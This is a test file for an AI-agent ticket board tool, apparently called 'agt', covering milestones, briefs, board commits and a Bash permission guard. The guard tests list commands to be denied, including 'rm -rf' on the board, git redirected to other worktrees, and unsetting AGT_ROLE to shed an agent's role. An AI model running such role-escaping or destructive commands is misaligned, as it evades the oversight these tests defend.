  assert.ok(out.includes(`${ms}: ${want} agt milestone checked ${ms} --words "...", then agt milestone pass ${ms} --words "..." --accept-debts <debt>,...`), out);
  assert.equal(r.k('questions').out, out, 'the same id every time');
  assert.match(r.k('status').out, /^OWNER 0 item\(s\) hold work \(0 ticket\(s\) wait for the owner\), 1 to review \(agt questions\)$/m);
  assert.match(r.k('answer', ms, 'lolos').out, new RegExp(`${ms} is the gate of a milestone: the owner passes it with agt milestone pass ${ms} --words "lolos"`));
  r.k('milestone', 'checked', ms, '--words', 'sudah saya cek');
  assert.ok(r.k('questions').out.includes(`${ms}: ${ms}: all tickets done; the gate waits for you. Full tests: green · Debts due: 1 unpaid · Manual checks: 0 not reviewed.`));
  assert.match(r.k('milestone', 'pass', ms, '--words', 'lolos', '--accept-debts', 'slow.js:1').out, /GATE-PASSED/);
  assert.equal(r.k('questions').out.trim(), 'NONE');
  assert.match(r.k('status').out, /, 0 to review \(agt questions\)$/m);
});

test('guard: Bash writes into the board, the main tree, other worktrees, git in the main tree and AGT_ROLE changes are denied', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  const g = (inp) => {
    const o = sh(r.dir, AGT, ['guard'], { input: JSON.stringify({ cwd: r.dir, ...inp }) });
    return o.out.trim() ? JSON.parse(o.out).hookSpecificOutput : null;
  };
  const as = (who, command, cwd = r.dir) => g({ ...who, cwd, tool_name: 'Bash', tool_input: { command } })?.permissionDecision;
  const worker = { agent_id: 'w1', agent_type: 'agent-tickets:worker' };
  const reviewer = { agent_id: 'r1', agent_type: 'agent-tickets:reviewer' };
  const analyst = { agent_id: 'a1', agent_type: 'agent-tickets:analyst' };
  const B = '.agent-tickets';
  for (const cmd of [
    `echo x > ${B}/todo/t.md`, `echo x >> ${r.dir}/${B}/log/${id}.jsonl`, `printf x | tee -a ${B}/lessons.md`,
    `sed -i '' 's/a/b/' ${B}/settings.json`, `cp /tmp/x ${B}/done/`, `mv ${B}/review/x.md ${B}/done/`, `rm -rf ${B}/todo`,
    `cd ${B} && touch todo/x.md`, `bash -c "echo hi > ${B}/todo/y.md"`,
    'echo hi > app.txt', `cd ${wt} && cp app.txt ${r.dir}/app.txt`, `sed -i.bak -e s/one/1/ app.txt`, 'rm app.txt',
    'git merge agt/x', `git -C ${r.dir} commit -am x`, 'git stash', 'git add app.txt',
    'unset AGT_ROLE; agt land', 'AGT_ROLE= agt land', 'export AGT_ROLE=analyst', 'env -i agt land', 'env -u AGT_ROLE agt land',
  ]) assert.equal(as(worker, cmd), 'deny', cmd);
  // git aimed at another tree: -C, --work-tree, --git-dir, GIT_WORK_TREE, GIT_DIR
  for (const cmd of [
    `git --work-tree ${r.dir} commit -am x`, `git --work-tree=${r.dir} add app.txt`, `git -C ${wt} --work-tree .. commit -am x`,
    `git --git-dir=${r.dir}/.git commit -am x`, `git --git-dir ${r.dir}/.git --work-tree ${wt} commit -am x`, `GIT_WORK_TREE=${r.dir} git add .`,
    `export GIT_DIR=${r.dir}/.git; git commit -am x`,
  ]) assert.equal(as(worker, cmd, wt), 'deny', cmd);
  // its own worktree through those options is its own
  assert.equal(as(worker, `git -C ${wt} commit -am x`), undefined);
  assert.equal(as(worker, `git --work-tree=${wt} --git-dir=${r.dir}/.git/worktrees/${id} commit -am x`), undefined);
  // not denied (and not approved: the user's permission flow decides): its
  // own worktree, scratch copies outside the project, reads in the main tree
  for (const [cmd, cwd] of [
    ['echo four >> app.txt && git commit -qam x', wt], [`cd ${wt} && git merge main`, r.dir], ['npm test > /tmp/out.log 2>&1', r.dir],
    [`d=$(mktemp -d) && git -C ${r.dir} archive HEAD | tar -x -C "$d"`, r.dir], ['grep -n "a > b" app.txt', r.dir], ['cat app.txt >/dev/null', r.dir],
    ['cat <<EOF > /tmp/agt-note.txt\necho > app.txt\nEOF', r.dir],
  ]) assert.equal(as(worker, cmd, cwd), undefined, cmd);
  assert.equal(as(worker, 'agt show 1 2>&1 | head'), undefined); // gets the prefix like any call
  // another worker may not touch this ticket's worktree
  assert.equal(as({ agent_id: 'w2', agent_type: 'agent-tickets:worker' }, `echo x > ${wt}/app.txt`), 'deny');
  // the reviewer: labels in its ticket's worktree yes, the main tree no
  r.k('agent', id, 'reviewer', 'r1');
  assert.equal(as(reviewer, 'git commit -qam labels', wt), undefined);
  assert.equal(as(reviewer, 'echo x > app.txt'), 'deny');
  // the analyst: its notes and lessons.md yes, code, the rest of the board and git no
  assert.equal(as(analyst, `echo x > ${B}/notes/n.md`), undefined);
  assert.equal(as(analyst, `echo x >> ${B}/lessons.md`), undefined);
  assert.equal(as(analyst, 'echo x > src/a.js'), 'deny');
  assert.equal(as(analyst, 'echo x > /tmp/agt-analyst-scratch.txt'), undefined);
  assert.equal(as(analyst, `echo x > ${B}/todo/t.md`), 'deny');
  assert.equal(as(analyst, `echo x > ${wt}/app.txt`), 'deny');
  assert.equal(as(analyst, 'git commit -am x'), 'deny');
});

test('LIFE-T22 on a landed ticket: the amend reopens it to its DoD stage; the change lands on top of main', () => {
  const r = repo();
  const id = todo(r);
  passed(r, id);
  assert.match(r.k('land').out, /LANDED/);
  const ms = fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1];
  assert.match(r.k('milestone', 'pass', ms, '--words', 'lolos').out, /GATE-PASSED/);
  let o = r.k('amend', id, '--words', 'baris lima juga');
  assert.match(o.out, /AMENDED[\s\S]*MILESTONE \S+ MS-\d{12}: its milestone's gate had passed[\s\S]*REOPENED \S+ todo[\s\S]*BACK \S+ todo to its worker w1/);
  assert.equal(phase(r, id), 'todo dod-stage');
  assert.notEqual(fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1], ms);
  assert.match(r.k('next').out, new RegExp(`DOD ${id} resume w1`));
  assert.match(r.k('write', id, 'Request', 'Baris empat dan lima ada.', { role: 'analyst' }).out, /WROTE/);
  r.k('propose', id, '--done-when', '- [ ] app.txt punya baris lima', '--out-of-scope', 'Tidak mengubah check.js', W);
  assert.match(r.k('dod-verdict', id, 'agree', '--note', 'pas', R).out, /READY/);
  o = r.k('start', id);
  assert.match(o.out, /STARTED/);
  const wt = wtOf(r, id);
  assert.equal(fs.readFileSync(path.join(wt, 'app.txt'), 'utf8'), 'one\ntwo\nthree\nfour\n');
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\nfive\n');
  r.k('write', id, 'Handoff', 'baris lima', W);
  assert.match(r.k('submit', id, W).out, /SUBMITTED/);
  // the reopened ticket starts its review rounds again
  assert.match(r.k('next').out, new RegExp(`REVIEW ${id} work round 1 resume r1`));
  r.k('verdict', id, 'pass', '--note', 'ok', R);
  assert.match(r.k('land').out, /LANDED \S+ at \S+ \(1 files/);
  assert.equal(fs.readFileSync(path.join(r.dir, 'app.txt'), 'utf8'), 'one\ntwo\nthree\nfour\nfive\n');
});

test('DOD-30: once a reviewer is recorded or a DoD proposed, only the owner makes a ticket light', () => {
  const r = repo();
  const a = todo(r, 'A');
  assert.match(r.k('set', a, 'light=true', { role: 'analyst' }).out, /SET \S+ light=true/);
  r.k('set', a, 'light=false', { role: 'analyst' });
  r.k('agent', a, 'worker', 'w1');
  r.k('propose', a, '--done-when', '- [ ] x', '--out-of-scope', 'y', W);
  let o = r.k('set', a, 'light=true', { role: 'analyst' });
  assert.equal(o.code, 6);
  assert.match(o.out, /only the owner does \(DOD-30\)/);
  assert.match(r.k('set', a, 'light=true').out, /owner's words are needed/);
  o = r.k('set', a, 'light=true', '--words', 'tidak perlu reviewer');
  assert.match(o.out, /SET \S+ light=true[\s\S]*SEALED[\s\S]*READY/);
  assert.match(fs.readFileSync(ticketFile(r, a), 'utf8'), /Owner made it a light ticket, without its reviewer: "tidak perlu reviewer"/);
  const b = todo(r, 'B');
  r.k('agent', b, 'reviewer', 'r1');
  assert.equal(r.k('set', b, 'light=true', { role: 'analyst' }).code, 6);
});

// ----- security round: role from ancestors, board commits, AGT-44, TNRCT4 -----

test('SRZV7G: a process an agent started keeps its role with the environment emptied; another board stays free', () => {
  const r = repo();
  const mark = createHash('sha1').update(r.dir).digest('hex').slice(0, 12);
  const as = (m, cmd) => sh(r.dir, 'sh', ['-c', `export AGT_ROLE=worker AGT_AGENT=w1 AGT_BOARD=${m}; ${cmd}; exit $?`]);
  let o = as(mark, `env -u AGT_ROLE -u AGT_AGENT ${AGT} milestone new`);
  assert.equal(o.code, 6, o.out);
  assert.match(o.out, /REFUSED `agt milestone new` is not the worker's to run/);
  o = as('000000000000', `env -u AGT_ROLE -u AGT_AGENT ${AGT} milestone new`);
  assert.match(o.out, /MILESTONE-CREATED/);
  // the tests agt submit runs drop AGT_ROLE; agt run by them is still the worker's
  const id = todo(r);
  const wt = started(r, id);
  commit(wt, 'app.txt', 'one\nfour\n');
  r.k('write', id, 'Handoff', 'x', W);
  const out = path.join(tmpdir('agt-out-'), 'from-tests.txt');
  as(mark, `${AGT} submit ${id} --tests '${AGT} milestone new > ${out} 2>&1'`);
  assert.match(fs.readFileSync(out, 'utf8'), /REFUSED `agt milestone new` is not the worker's to run/);
});

test('AQ1K08: commands leave the board uncommitted; commit-board commits it, with the repo hooks, and not mid cherry-pick or land', () => {
  const r = repo();
  const id = todo(r);
  const dirty = () => r.git('status', '--porcelain', '--', '.agent-tickets').out.trim();
  r.k('commit-board');
  assert.equal(dirty(), '');
  const head = r.git('rev-parse', 'HEAD').out.trim();
  let o = r.k('set', id, 'title=Judul baru');
  assert.equal(o.code, 0, o.out);
  assert.notEqual(dirty(), ''); // no commit after a command
  assert.equal(r.git('rev-parse', 'HEAD').out.trim(), head);
  assert.equal(r.k('commit-board', W).code, 6); // the foreman's alone
  const hook = path.join(r.dir, '.git', 'hooks', 'pre-commit');
  fs.writeFileSync(hook, '#!/bin/sh\necho "lint says no" >&2\nexit 1\n', { mode: 0o755 });
  o = r.k('commit-board');
  assert.equal(o.code, 1);
  assert.match(o.out, /NOT-COMMITTED .*lint says no/);
  assert.equal(r.git('diff', '--cached', '--name-only').out.trim(), ''); // left unstaged
  fs.rmSync(hook);
  // in the middle of a cherry-pick (or merge, rebase, git am, revert): not committed
  const cp = path.join(r.dir, '.git', 'CHERRY_PICK_HEAD');
  fs.writeFileSync(cp, r.git('rev-parse', 'HEAD').out.trim() + '\n');
  assert.match(r.k('commit-board').out, /NOT-COMMITTED .*middle of a cherry-pick/);
  fs.rmSync(cp);
  // a land running (seen under the board lock): land commits the board itself
  const lock = path.join(r.dir, '.agent-tickets', '.land.lock');
  fs.mkdirSync(lock);
  fs.writeFileSync(path.join(lock, 'pid'), String(process.pid));
  assert.match(r.k('commit-board').out, /NOT-COMMITTED a land is running/);
  fs.rmSync(lock, { recursive: true });
  o = r.k('commit-board', '--message', 'Board: batch');
  assert.match(o.out, /COMMITTED \w+ the board on/);
  assert.equal(dirty(), '');
  assert.equal(r.git('log', '-1', '--format=%s').out.trim(), 'Board: batch');
  assert.match(r.k('commit-board').out, /NOTHING/);
});

test('AGT-44: failed submits that name no failing test are the same failure only on the third', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  commit(wt, 'app.txt', 'BROKEN\n');
  r.k('write', id, 'Handoff', 'x', W);
  assert.equal(r.k('submit', id, '--tests', 'none', W).code, 1); // only node check.js: no test named
  assert.equal(r.k('submit', id, W).code, 1);
  assert.doesNotMatch(r.k('next').out, /STUCK/);
  assert.equal(r.k('submit', id, W).code, 1);
  assert.match(r.k('next').out, new RegExp(`^STUCK ${id} worker w1: 3 failed submits in a row; `, 'm'));
});

test('TNRCT4: only a debt label added after the accept, due at the ticket\'s milestone and naming the ticket in parentheses, lets it land', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  const ms = fs.readFileSync(ticketFile(r, id), 'utf8').match(/milestone: (\S+)/)[1];
  // a label written during the work, before the accept, does not count
  let text = `one\nfour\n${c(`TechDebt Shortcut ${ms}: ditulis sebelum diterima (${id})`, '#')}\n`;
  commit(wt, 'app.txt', text);
  r.k('write', id, 'Handoff', 'x', W);
  r.k('submit', id, '--tests', 'node --test t.test.mjs', W);
  r.k('verdict', id, 'reject', '--note', 'kurang', '--grounds', 'done-when:1', R);
  text += 'five\n';
  commit(wt, 'app.txt', text);
  r.k('submit', id, W);
  r.k('verdict', id, 'reject', '--note', 'kurang', '--grounds', 'done-when:2', R);
  assert.match(r.k('owner', id, 'accept', '--words', 'terima').out, /PASSED/);
  const debt = () => new RegExp(`^DEBT ${id} `, 'm').test(r.k('next').out);
  assert.ok(debt());
  for (const label of [`TechDebt Shortcut MS-261213120001: milestone lain (${id})`, `TechDebt Shortcut ${ms}: tanpa kurung ${id}`]) {
    text += c(label, '#') + '\n';
    commit(wt, 'app.txt', text);
    assert.ok(debt(), label);
  }
  assert.match(r.k('labels').out, new RegExp(`DEBT-UNLABELLED ${id}`));
  text += c(`TechDebt Shortcut ${ms}: baris dua belum ada (${id})`, '#') + '\n';
  commit(wt, 'app.txt', text);
  assert.ok(!debt());
  assert.match(r.k('land').out, /LANDED/);
  assert.doesNotMatch(r.k('labels').out, /DEBT-UNLABELLED/);
});

test('help: every command explains itself', () => {
  const r = repo();
  const list = r.k('help').out;
  for (const c of ['init', 'new', 'next', 'land', 'guard', 'context', 'workers', 'questions', 'propose', 'dod-verdict', 'verdict', 'owner', 'amend', 'cancel', 'doctor', 'session-start', 'subagent-stop']) {
    assert.match(list, new RegExp(`^${c} `, 'm'));
    assert.match(r.k(c, '--help').out, /^agt .*\nWho: /);
  }
});

// ----- agt brief (§108) -----

const noVar = (out) => assert.doesNotMatch(out, /\{\w+\}/, 'an unreplaced {var}');

test('SET-5: three fast runs above 80% of the threshold print NEARING; agt status shows the last fast runs', async () => {
  const r = repo({ fast_test_threshold_seconds: 10 });
  const id = todo(r);
  const log = path.join(r.dir, '.agent-tickets', 'log', `${id}.jsonl`);
  for (const sec of [9, 8.5, 9.2]) fs.appendFileSync(log, JSON.stringify({ t: `2026-12-14 10:0${sec}`, event: 'test', kind: 'submit', parts: [{ kind: 'fast', command: 'x', exit: 0, seconds: sec }] }) + '\n');
  assert.match(r.k('status').out, /FAST-TESTS last 3 run\(s\): .*of fast_test_threshold_seconds 10/);
  const B = await import('../core/board.mjs');
  const { fastNearing } = await import('../core/cmd-board.mjs');
  assert.match(fastNearing(B.openBoard({ cwd: r.dir })), /^NEARING fast tests: the last 3 runs took .* of fast_test_threshold_seconds 10/);
  fs.appendFileSync(log, JSON.stringify({ t: '2026-12-14 10:10', event: 'test', kind: 'submit', parts: [{ kind: 'fast', command: 'x', exit: 0, seconds: 2 }] }) + '\n');
  assert.equal(fastNearing(B.openBoard({ cwd: r.dir })), null); // a quick run ends the warning
});

test('propose: several --done-when flags keep every line', () => {
  const r = repo();
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  r.k('propose', id, '--done-when', '- [ ] baris satu', '--done-when', '- [ ] baris dua', '--out-of-scope', 'tidak ada', W);
  const f = fs.readFileSync(ticketFile(r, id), 'utf8');
  assert.match(f, /- \[ \] baris satu\n- \[ \] baris dua/);
});

test('TKT-18: the brief names with its full path each note a ticket\'s Background points to', () => {
  const r = repo();
  fs.mkdirSync(path.join(r.dir, '.agent-tickets', 'notes'), { recursive: true });
  fs.writeFileSync(path.join(r.dir, '.agent-tickets', 'notes', 'rencana.md'), '# Rencana\n');
  const id = idOf(r.k('new', 'X', '--todo', '--milestone', 'next', '--request', 'Y ada.', '--background', 'Context: .agent-tickets/notes/rencana.md dan .agent-tickets/notes/hilang.md', { role: 'analyst' }).out);
  r.k('agent', id, 'worker', 'w1');
  const o = r.k('brief', id, '--role', 'worker', W).out;
  assert.match(o, new RegExp(`READ FIRST ${path.join(r.dir, '.agent-tickets', 'notes', 'rencana.md').replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}`));
  assert.match(o, /MISSING NOTE .*hilang\.md/);
});

test('brief: each stage of a ticket prints its own blocks, read from the board', () => {
  const r = repo();
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  // DoD stage
  let o = r.k('brief', id, '--role', 'worker', W);
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, /Stage: dod · mode: first/);
  assert.match(o.out, /No worktree: DoD stage, read the main tree/);
  assert.match(o.out, /Check, in this order/);
  assert.match(o.out, /DOD-PROPOSED/);
  assert.doesNotMatch(o.out, /Out of scope is a wall|Land sent it back|Code labels/);
  assert.match(o.out, /## The ticket — .*\n\n# Tambah baris/);
  noVar(o.out);
  // the reviewer has nothing to do yet; a reviewer cannot read a worker's brief
  o = r.k('brief', id, '--role', 'reviewer', R);
  assert.equal(o.code, 6);
  assert.match(o.out, /nothing for a reviewer to do on it now/);
  assert.equal(r.k('brief', id, '--role', 'worker', R).code, 6);
  // DoD returned
  r.k('propose', id, '--done-when', '- [ ] app.txt punya baris baru\n- [ ] check.js tetap hijau', '--out-of-scope', 'Tidak mengubah check.js', W);
  r.k('agent', id, 'reviewer', 'r1');
  o = r.k('brief', id, '--role', 'reviewer', R);
  assert.match(o.out, /Stage: dod/);
  assert.match(o.out, /agt dod-verdict \S+ agree/);
  assert.doesNotMatch(o.out, /Sabotage check|dod amended/);
  noVar(o.out);
  assert.equal(r.k('brief', id, '--role', 'worker', W).code, 6);
  r.k('dod-verdict', id, 'return', '--note', 'terlalu kosong', R);
  o = r.k('brief', id, '--role', 'worker', W);
  assert.match(o.out, /mode: returned/);
  assert.match(o.out, /When the reviewer returns the DoD/);
  // another worker is told the ticket is not its own
  o = r.k('brief', id, '--role', 'worker', { role: 'worker', agent: 'w9' });
  assert.equal(o.code, 6);
  assert.match(o.out, /belongs to worker w1, not to you \(w9\)/);
  // work stage
  r.k('propose', id, '--done-when', '- [ ] app.txt punya baris baru\n- [ ] check.js tetap hijau', '--out-of-scope', 'Tidak mengubah check.js', W);
  r.k('dod-verdict', id, 'agree', '--note', 'pas', R);
  assert.equal(r.k('brief', id, '--role', 'worker', W).code, 6); // ready, waits for start
  r.k('start', id);
  const wt = wtOf(r, id);
  o = r.k('brief', id, '--role', 'worker', W);
  assert.match(o.out, /Stage: work · mode: started/);
  assert.match(o.out, new RegExp(`Worktree: ${wt}`));
  assert.match(o.out, /Tests: fast `node check.js`; full `node --test t.test.mjs`/);
  assert.match(o.out, /Out of scope is a wall/);
  assert.match(o.out, /Code labels/);
  assert.doesNotMatch(o.out, /Check, in this order|\*\*Rejected\*\*|DEBT-LABELLED/);
  noVar(o.out);
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\n');
  r.k('write', id, 'Handoff', 'Baris empat.', W);
  assert.match(r.k('submit', id, '--tests', 'node --test t.test.mjs', W).out, /SUBMITTED/);
  // review round 1
  o = r.k('brief', id, '--role', 'reviewer', R);
  assert.match(o.out, /Stage: work · status review/);
  assert.match(o.out, /Sabotage check/);
  assert.match(o.out, /The change to judge: git -C \S+ diff main\.\.\.HEAD/);
  assert.match(o.out, /specific tests `node --test t.test.mjs`/);
  assert.doesNotMatch(o.out, /A later round|agt dod-verdict/);
  noVar(o.out);
  // rejection: the worker's rejected block
  r.k('verdict', id, 'reject', '--note', 'baris tidak ada', '--grounds', 'done-when:1', R);
  o = r.k('brief', id, '--role', 'worker', W);
  assert.match(o.out, /mode: rejected/);
  assert.match(o.out, /\*\*Rejected\*\*: the findings are the last entry/);
  assert.match(o.out, /Why you are here: rejected/);
  assert.doesNotMatch(o.out, /Land sent it back/);
  noVar(o.out);
  // review round 2: a later round, judged since the rejected commit
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\nfive\n');
  r.k('submit', id, W);
  o = r.k('brief', id, '--role', 'reviewer', R);
  assert.match(o.out, /mode: later-round/);
  assert.match(o.out, /Round 2/);
  assert.match(o.out, /A later round/);
  assert.match(o.out, /git -C \S+ log --oneline [0-9a-f]{12}\.\.HEAD/);
  noVar(o.out);
  // passed: nothing left for the reviewer or the worker
  r.k('verdict', id, 'pass', '--note', '1: ok', '--note', '2: ok', R);
  assert.match(r.k('brief', id, '--role', 'reviewer', R).out, /nothing for a reviewer/);
  assert.match(r.k('brief', id, '--role', 'worker', W).out, /nothing for a worker/);
});

test('brief: the analyst gets the block of its job; an unknown job is refused', () => {
  const r = repo();
  const A = { role: 'analyst' };
  let o = r.k('brief', '--role', 'analyst', '--job', 'split', A);
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, /## Split/);
  assert.doesNotMatch(o.out, /## Tickets|## Notes|## Lessons/);
  noVar(o.out);
  o = r.k('brief', '--role', 'analyst', '--job', 'prerequisite', A);
  assert.match(o.out, /prerequisite another ticket's worker found/);
  assert.match(o.out, /## Tickets/);
  assert.notEqual(r.k('brief', '--role', 'analyst', '--job', 'koding', A).code, 0);
});

test('AGT-22, LIFE-T6: the owner has a ticket split before work starts; one taken up, proposed, sealed or stopped for a prerequisite is refused', () => {
  const r = repo();
  const A = { role: 'analyst' };
  const splitBrief = (id) => r.k('brief', id, '--role', 'analyst', '--job', 'split', A);
  const blockedBy = (id) => fs.readFileSync(ticketFile(r, id), 'utf8').match(/blocked_by: \[(.*)\]/)[1];
  const first = todo(r, 'Penghalang');
  const id = todo(r, 'Besar');
  assert.equal(splitBrief(id).code, 0, 'untouched');
  r.k('set', id, `blocked_by=${first}`, A);
  assert.equal(phase(r, id), 'todo blocked');
  const o = splitBrief(id);
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, /all of it at once/);
  const made = r.k('split', id, 'Dua', 'Dua jadi.', 'Tiga', 'Tiga jadi.', A).out.match(/into (\S+) (\S+)/).slice(1);
  for (const part of made) {
    assert.equal(blockedBy(part), first, 'a part waits for what the original waited for');
    assert.equal(phase(r, part), 'todo blocked');
  }
  // a stop for a prerequisite is the foreman's to clear
  r.k('agent', first, 'worker', 'w1');
  const taken = splitBrief(first);
  assert.equal(taken.code, 6, 'a worker is on it');
  assert.match(taken.out, /neither stopped as too big nor untouched/);
  r.k('stop', first, '--prerequisite', 'x dulu', '--at', 'a.txt:1', W);
  assert.equal(splitBrief(first).code, 6, 'prerequisite');
  const other = todo(r, 'Lain');
  r.k('agent', other, 'worker', 'w2');
  r.k('propose', other, '--done-when', '- [ ] satu', '--out-of-scope', 'lain', { role: 'worker', agent: 'w2' });
  assert.equal(splitBrief(other).code, 6, 'proposed');
  r.k('agent', other, 'reviewer', 'r1');
  r.k('dod-verdict', other, 'agree', '--note', 'pas', R);
  assert.match(phase(r, other), /ready/);
  assert.equal(splitBrief(other).code, 6, 'sealed');
});

test('MODE-6: every tag in modes/*.md is one a brief selects', async () => {
  const { briefCombos, fastTags, RISK_TAG } = await import('../core/cmd-brief.mjs');
  const selectable = new Set([RISK_TAG, ...briefCombos().flatMap(([role, stage, mode, , fast]) => (fast ? fastTags(role, stage, mode) : [role, `${role}:${stage}`]))]);
  const modes = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'modes');
  for (const f of fs.readdirSync(modes))
    for (const m of fs.readFileSync(path.join(modes, f), 'utf8').matchAll(/^@@ (.+)$/gm))
      for (const tag of m[1].split(',').map((x) => x.trim())) assert.ok(selectable.has(tag), `${f}: ${tag}`);
});

test('brief: every tag in roles/*.md is selectable, and every brief agt can print has text', async () => {
  const { briefCombos, fastTags, roleText } = await import('../core/cmd-brief.mjs');
  const combos = briefCombos();
  const roles = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'roles');
  for (const f of fs.readdirSync(roles)) {
    const role = f.replace(/\.md$/, '');
    const selectable = new Set(combos.filter((x) => x[0] === role).flatMap((x) => x[3]));
    assert.ok(selectable.size, `${role} has no brief`);
    for (const line of fs.readFileSync(path.join(roles, f), 'utf8').split('\n')) {
      const m = line.match(/^@@ (.+)$/);
      if (m) for (const tag of m[1].split(',').map((x) => x.trim())) assert.ok(selectable.has(tag), `${f}: tag ${tag} is never selected`);
    }
  }
  const vars = { id: 'X', language: 'L', root: '/r', wt: '/w', milestone: 'MS-1', since: 'abc' };
  for (const [role, stage, mode, tags, fast] of combos) {
    const always = roleText(role, ['always'], vars);
    const text = roleText(role, tags, vars) + (fast ? roleText('../modes/fast', role === 'foreman' && stage === 'board' ? ['foreman'] : fastTags(role, stage, mode).slice(1), vars) : '');
    assert.ok(text.length > always.length, `${role} ${stage} ${mode || ''}: nothing beyond the always blocks`);
    noVar(text);
    // Only the foreman of balanced and safe reads the code labels among its rules.
    if (role !== 'foreman' || fast) assert.doesNotMatch(text, /<!--/);
  }
});

// ----- from kerjaan2: hang guard, SessionStart, SubagentStop, doctor -----

test('hang guard: commands that never end are denied to our agents in any repo; normal ones are not', () => {
  const r = repo();
  const id = todo(r);
  const wt = started(r, id);
  const plain = tmpdir('agt-plain-');
  sh(plain, 'git', ['init', '-q']);
  const worker = { agent_id: 'w1', agent_type: 'agent-tickets:worker' };
  const g = (cwd, command, who = worker) => {
    const o = sh(cwd, AGT, ['guard'], { input: JSON.stringify({ cwd, ...who, tool_name: 'Bash', tool_input: { command } }) });
    return o.out.trim() ? JSON.parse(o.out).hookSpecificOutput : null;
  };
  const hangs = ['tail -f run.log', 'tail --follow=name x.log', 'cat > /tmp/x', 'echo a && tee out.txt', 'watch -n 5 agt next', 'until [ -s out ]; do sleep 5; done', 'while true; do agt show 1; sleep 30; done'];
  for (const cwd of [wt, plain]) {
    for (const c of hangs) {
      const d = g(cwd, c);
      assert.equal(d?.permissionDecision, 'deny', c);
      assert.match(d.permissionDecisionReason, /^agent-tickets: this command was refused before it ran/, c);
    }
  }
  assert.equal(g(wt, 'tail -f run.log', { agent_id: 'r1', agent_type: 'agent-tickets:reviewer' }).permissionDecision, 'deny');
  // the foreman and agents that are not ours are left alone
  assert.equal(g(wt, 'tail -f run.log', {}), null);
  assert.equal(g(wt, 'tail -f run.log', { agent_id: 'k1', agent_type: 'kerjaan2:worker' }), null);
  const fine = ['for i in 1 2 3; do sleep 1; done', 'i=0; while [ $i -lt 5 ]; do sleep 1; i=$((i+1)); done', 'tail -n 50 run.log', "cat > notes.txt <<'EOF'\nhalo\nEOF", 'cat app.txt | tee copy.txt', 'git commit -m "tail -f is gone"'];
  for (const c of fine) {
    assert.notEqual(g(wt, c)?.permissionDecision, 'deny', c);
    // outside a board's repo a normal command gets only the role prefix (§115)
    assert.equal(g(plain, c)?.permissionDecision, undefined, c);
  }
});

test('session-start: a board with work in flight tells the session it is the foreman; nothing in flight says nothing', () => {
  const r = repo();
  const ss = (cwd = r.dir) => {
    const o = sh(cwd, AGT, ['session-start'], { input: JSON.stringify({ cwd, hook_event_name: 'SessionStart', source: 'startup' }) });
    assert.equal(o.code, 0, o.out);
    return o.out.trim() ? JSON.parse(o.out).hookSpecificOutput : null;
  };
  assert.equal(ss(), null); // IDLE
  const id = todo(r);
  r.k('agent', id, 'worker', 'w1');
  let h = ss();
  assert.equal(h.hookEventName, 'SessionStart');
  assert.match(h.additionalContext, /You are the foreman \(skill agent-tickets\)/);
  assert.match(h.additionalContext, new RegExp(`WAIT ${id} worker w1`));
  assert.match(h.additionalContext, /agt status/);
  assert.doesNotMatch(h.additionalContext, /wait for the owner: run/);
  r.k('question', 'new', 'Warna apa?', '--ticket', id, W);
  h = ss();
  assert.match(h.additionalContext, /1 item\(s\) wait for the owner: run `agt questions`/);
  assert.doesNotMatch(h.additionalContext, /^(OWNER|IDLE|BUSY)/m);
  // a ready ticket alone: START is the foreman's choice, not work in flight
  const r2 = repo();
  ready(r2, todo(r2, 'Ringan', ['--light']), { light: true });
  assert.match(r2.k('next').out, /^START /m);
  assert.equal(sh(r2.dir, AGT, ['session-start'], { input: JSON.stringify({ cwd: r2.dir }) }).out, '');
  // §125: a NOTE (an old context_limit) alone is no work in flight: the hook stays silent on an idle board
  const r3 = repo({ context_limit: 50 });
  assert.match(r3.k('next').out, /^NOTE /m);
  assert.equal(sh(r3.dir, AGT, ['session-start'], { input: JSON.stringify({ cwd: r3.dir }) }).out, '');
  // no board, not a repo: nothing; settings that cannot be read: said briefly
  const plain = tmpdir('agt-plain-');
  assert.equal(ss(plain), null);
  sh(plain, 'git', ['init', '-q']);
  assert.equal(ss(plain), null);
  fs.writeFileSync(path.join(r.dir, '.agent-tickets', 'settings.json'), '{ broken');
  assert.match(ss().additionalContext, /^agent-tickets: the board here cannot be read\. .*settings\.json/);
  // even with a role in the environment it is never refused
  const o = sh(r2.dir, AGT, ['session-start'], { input: '{}', env: { AGT_ROLE: 'worker', AGT_AGENT: 'w1' } });
  assert.equal(o.code, 0, o.out);
});

test('AGT-53..57 pause: nothing is sent; each ticket is paused when it stops; resume sends its agent again', () => {
  const r = repo();
  const id = todo(r);
  const id2 = todo(r, 'Kedua');
  r.k('agent', id, 'worker', 'w1');
  const stop = (agent_id, agent_type = 'agent-tickets:worker') => sh(r.dir, AGT, ['subagent-stop'], { input: JSON.stringify({ cwd: r.dir, hook_event_name: 'SubagentStop', agent_type, agent_id, stop_hook_active: false }) });
  const paused = (t) => fs.readFileSync(path.join(r.dir, '.agent-tickets', 'log', `${t}.jsonl`), 'utf8').trim().split('\n').map(JSON.parse).filter((e) => e.event === 'paused');
  assert.notEqual(r.k('pause').code, 0, 'the owner\'s words are needed');
  assert.notEqual(r.k('pause', '--words', 'berhenti dulu', W).code, 0, 'not the worker\'s to run');
  assert.notEqual(r.k('resume', '--words', 'lanjut').code, 0, 'not paused');
  // a bad --ended writes nothing (review)
  assert.notEqual(r.k('pause', '--words', 'berhenti dulu', '--ended', id2).code, 0, 'no agent at work on it');
  assert.notEqual(r.k('resume', '--words', 'lanjut').code, 0, 'the refused pause was not recorded');
  let o = r.k('pause', '--words', 'berhenti dulu');
  assert.equal(o.code, 0, o.out);
  assert.match(o.out, new RegExp(`PAUSED-NOW ${id2}`));
  assert.match(o.out, new RegExp(`FINISH ${id} worker w1`));
